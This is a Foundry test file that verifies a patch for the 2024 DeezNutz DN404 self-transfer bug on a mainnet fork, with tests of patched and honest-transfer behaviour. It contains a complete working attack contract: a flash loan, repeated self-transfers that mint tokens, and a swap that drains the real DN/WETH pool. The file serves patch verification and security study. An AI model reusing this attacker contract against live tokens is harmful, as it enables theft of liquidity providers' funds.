// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the DeezNutz (DN404 + reflections) self-transfer exploit (Feb 2024).
//
// The fix (patch/fix.diff): in DN404Reflect._transfer, when `from == to` the recipient's new
// `rOwned` (and `tOwned` for excluded accounts) is computed from the sender's already-debited
// copy instead of from a second copy read before the debit. A self-transfer then nets to zero
// (minus any reflection fee) instead of minting `amount`. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the on-chain
// contract's exact compiler settings, immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-02-DeezNutz404_exp --match-path test/DeezNutz404_patch.sol -vv

IBalancerVault constant VAULT_ = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
IERC20 constant WETH_ = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IERC20 constant DN = IERC20(0xb57E874082417b66877429481473CF9FCd8e0b8a);
IUniswapV2Router constant ROUTER_ = IUniswapV2Router(payable(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D));
address constant PAIR = 0x1fB4904b26DE8C043959201A63b4b23C414251E2;

interface IDeezNutzFee {
    function getTaxFee() external returns (uint256); // not marked view in DeezNutz.sol
}

/// The DeFiHackLabs attack from test/DeezNutz404_exp.sol (run inline in the test there), moved
/// into its own contract so it can run against both versions. Same calls, same amounts.
contract DeezNutzAttacker {
    function run() external {
        address[] memory tokens = new address[](1);
        tokens[0] = address(WETH_);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 2000 ether;
        VAULT_.flashLoan(address(this), tokens, amounts, "");
    }

    function receiveFlashLoan(address[] memory, uint256[] memory, uint256[] memory, bytes memory) external {
        WETH_.approve(address(ROUTER_), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(WETH_);
        path[1] = address(DN);
        ROUTER_.swapExactTokensForTokens(WETH_.balanceOf(address(this)), 0, path, address(this), type(uint256).max);

        for (uint256 x = 0; x < 5; x++) {
            DN.transfer(address(this), DN.balanceOf(address(this)));
        }

        DN.approve(address(ROUTER_), type(uint256).max);
        path[0] = address(DN);
        path[1] = address(WETH_);
        DN.transfer(PAIR, DN.balanceOf(address(this)) / 20); // to pass k value test.
        ROUTER_.swapExactTokensForTokens(DN.balanceOf(address(this)), 0, path, address(this), type(uint256).max);

        WETH_.transfer(msg.sender, 2001 ether);
    }
}

contract DeezNutzPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xb57e874082417b66877429481473cf9fcd8e0b8a.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 19_277_802);
        vm.label(address(DN), "DeezNutz");
        vm.label(PAIR, "DN/WETH pair");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(DN), code);
    }

    /// Buy DN for an honest EOA. Kept small: DN404 mints one ERC-721 per whole DN to EOAs, and
    /// the pool prices DN at ~1M per WETH.
    function _buyDN(address who, uint256 wethIn) internal returns (uint256 bought) {
        deal(address(WETH_), who, wethIn);
        address[] memory path = new address[](2);
        path[0] = address(WETH_);
        path[1] = address(DN);
        vm.startPrank(who);
        WETH_.approve(address(ROUTER_), type(uint256).max);
        ROUTER_.swapExactTokensForTokens(wethIn, 0, path, who, type(uint256).max);
        vm.stopPrank();
        bought = DN.balanceOf(who);
    }

    /// Control: the unpatched token lets the attacker mint DN by self-transfer and drain the pool.
    function test_vulnerable_selfTransferDrainsPool() public {
        uint256 pairWethBefore = WETH_.balanceOf(PAIR);
        DeezNutzAttacker attacker = new DeezNutzAttacker();
        attacker.run();
        uint256 profit = WETH_.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WETH profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair WETH before", pairWethBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WETH after", WETH_.balanceOf(PAIR), 18);
        assertGt(profit, 47 ether, "vulnerable DeezNutz should be exploited");
        assertLt(WETH_.balanceOf(PAIR), pairWethBefore - 47 ether, "pool should lose its WETH");
    }

    /// The patched token: the same attack mints nothing, cannot repay the loan, and reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWethBefore = WETH_.balanceOf(PAIR);
        uint256 pairDnBefore = DN.balanceOf(PAIR);
        DeezNutzAttacker attacker = new DeezNutzAttacker();

        // WETH9's `require(balanceOf[src] >= wad)` on the 2,001 WETH repayment: empty revert data.
        vm.expectRevert(bytes(""));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker WETH", WETH_.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair WETH after", WETH_.balanceOf(PAIR), 18);
        assertEq(WETH_.balanceOf(address(attacker)), 0, "attacker must not profit");
        assertEq(WETH_.balanceOf(PAIR), pairWethBefore, "pool keeps its WETH");
        assertEq(DN.balanceOf(PAIR), pairDnBefore, "pool keeps its DN");
    }

    /// Run the attack's middle step on its own against the patched token: five self-transfers of
    /// the whole balance never add to it. Each one only pays the token's reflection fee (`taxFee`
    /// per mille, 25 = 2.5% at the fork block), exactly as an ordinary transfer does; the vulnerable
    /// token instead roughly doubles the balance each time.
    function test_patched_selfTransferKeepsBalance() public {
        _applyPatch();
        uint256 fee = IDeezNutzFee(address(DN)).getTaxFee();
        emit log_named_uint("taxFee (per mille)", fee);
        address alice = makeAddr("alice");
        uint256 bought = _buyDN(alice, 0.00002 ether);
        assertGt(bought, 0);
        uint256 supplyBefore = DN.totalSupply();

        uint256 expected = bought;
        vm.startPrank(alice);
        for (uint256 x = 0; x < 5; x++) {
            uint256 bal = DN.balanceOf(alice);
            assertTrue(DN.transfer(alice, bal));
            assertLe(DN.balanceOf(alice), bal, "a self-transfer must never add to the balance");
            expected -= (expected * fee) / 1000;
        }
        vm.stopPrank();

        emit log_named_decimal_uint("patched: alice DN bought", bought, 18);
        emit log_named_decimal_uint("patched: alice DN after 5 self-transfers", DN.balanceOf(alice), 18);
        // Only the fee is taken (alice's own share of the reflected fee is negligible).
        assertApproxEqRel(DN.balanceOf(alice), expected, 1e12, "self-transfer costs only the fee");
        assertEq(DN.totalSupply(), supplyBefore, "supply unchanged");
    }

    /// Honest transfers between two holders still work: the sender is debited `amount`, the
    /// recipient credited `amount` minus the reflection fee, and the recipient can sell.
    function test_patched_transferBetweenHoldersWorks() public {
        _applyPatch();
        uint256 fee = IDeezNutzFee(address(DN)).getTaxFee();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        uint256 bought = _buyDN(alice, 0.00002 ether);
        uint256 amount = bought / 3;

        vm.prank(alice);
        assertTrue(DN.transfer(bob, amount));
        emit log_named_decimal_uint("patched: alice DN after transfer", DN.balanceOf(alice), 18);
        emit log_named_decimal_uint("patched: bob DN after transfer", DN.balanceOf(bob), 18);
        assertApproxEqRel(DN.balanceOf(bob), amount - (amount * fee) / 1000, 1e12, "bob receives amount minus fee");
        assertApproxEqRel(DN.balanceOf(alice), bought - amount, 1e12, "alice debited amount");

        // Bob can sell what he received back into the pool.
        address[] memory path = new address[](2);
        path[0] = address(DN);
        path[1] = address(WETH_);
        uint256 bobDn = DN.balanceOf(bob);
        vm.startPrank(bob);
        DN.approve(address(ROUTER_), type(uint256).max);
        ROUTER_.swapExactTokensForTokensSupportingFeeOnTransferTokens(bobDn, 0, path, bob, type(uint256).max);
        vm.stopPrank();
        assertGt(WETH_.balanceOf(bob), 0, "bob sold his DN for WETH");
    }
}
